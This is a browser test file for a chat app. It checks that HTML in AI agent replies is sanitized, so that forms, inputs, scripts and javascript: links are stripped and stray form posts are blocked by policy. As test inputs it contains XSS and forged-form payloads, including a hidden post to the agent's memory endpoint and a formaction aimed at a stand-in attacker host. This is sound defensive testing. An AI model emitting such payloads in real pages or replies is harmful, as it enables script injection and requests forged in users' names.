import { afterAll, beforeAll, describe, expect, test } from "bun:test"
import { existsSync } from "node:fs"
import { join } from "node:path"
import { chromium, type Browser, type Page } from "playwright-core"
import { SECURITY_HEADERS } from "../server/guard"

// In a real browser: happy-dom drops and skips elements while DOMPurify walks them, so a test there proves nothing.
const CHROME = [
  "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome",
  "/usr/bin/google-chrome",
  "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
].find(existsSync)

describe.skipIf(!CHROME)("replies in the browser", () => {
  let browser: Browser
  let page: Page
  const posts: string[] = []
  let script = ""
  const app = Bun.serve({
    port: 0,
    hostname: "127.0.0.1",
    async fetch(req) {
      if (req.method === "POST") posts.push(await req.text())
      if (new URL(req.url).pathname === "/test.js") return new Response(script, { headers: { "content-type": "text/javascript; charset=utf-8" } })
      return new Response('<!doctype html><body><script src="/test.js"></script>', {
        headers: { ...SECURITY_HEADERS, "content-type": "text/html; charset=utf-8" },
      })
    },
  })

  // Starting Chrome takes a second or two.
  beforeAll(async () => {
    const built = await Bun.build({ entrypoints: [join(import.meta.dir, "fixture/replies.ts")], target: "browser", format: "iife" })
    script = await built.outputs[0]!.text()
    browser = await chromium.launch({ executablePath: CHROME })
    page = await browser.newPage()
    await page.goto(app.url.href)
  }, 30_000)
  afterAll(async () => {
    await browser?.close()
    await app.stop(true)
  })
  const shown = (text: string) => page.evaluate((text) => (window as unknown as { shown(text: string): string }).shown(text), text)

  test("a reply brings no form that could be sent in the user's name", async () => {
    const html = await shown(
      [
        '<form method="post" action="/agent-api/memory" enctype="text/plain"><input type="hidden" name="a"><button>자세히</button></form>',
        '<button type="submit" form="other" formaction="https://evil.example" formmethod="post">x</button>',
        '<input name="b"><input type="password"><textarea>c</textarea><select><option>d</option></select>',
      ].join("\n\n"),
    )
    expect(html).toContain('<button type="button">자세히</button>')
    expect(html).toContain('<button type="button">x</button>')
    expect(html).not.toMatch(/<(form|input|textarea|select|option)|action|evil/)
  })

  test("scripts go, and links open elsewhere without the opener", async () => {
    expect(await shown('<img src="x" onerror="alert(1)"><script>alert(1)</script>')).toBe('<p><img src="x"></p>')
    expect(await shown("[a](javascript:alert(1))")).not.toContain("javascript")
    expect(await shown("[a](https://example.com)")).toMatch(/target="_blank" rel="noopener noreferrer"/)
  })

  test("what replies are made of stays", async () => {
    expect((await shown("- [x] 끝\n- [ ] 남음")).match(/<input[^>]*type="checkbox"/g)).toHaveLength(2)
    expect(await shown("```sh\nls\n```")).toContain('data-act="copy"')
    expect(await shown("<details><summary>더</summary>내용</details>")).toContain("<summary>더</summary>")
    expect(await shown("| 가 |\n|---|\n| 1 |")).toContain("<td>1</td>")
  })

  test("a form that got into the page all the same is not sent", async () => {
    const refused = await page.evaluate(
      () =>
        new Promise<string>((resolve) => {
          document.addEventListener("securitypolicyviolation", (event) => resolve(event.violatedDirective), { once: true })
          document.body.innerHTML = '<form method="post" action="/agent-api/memory"><button>x</button></form>'
          setTimeout(() => document.querySelector("button")!.click(), 0)
        }),
    )
    expect(refused).toBe("form-action")
    expect(posts).toEqual([])
  })
})
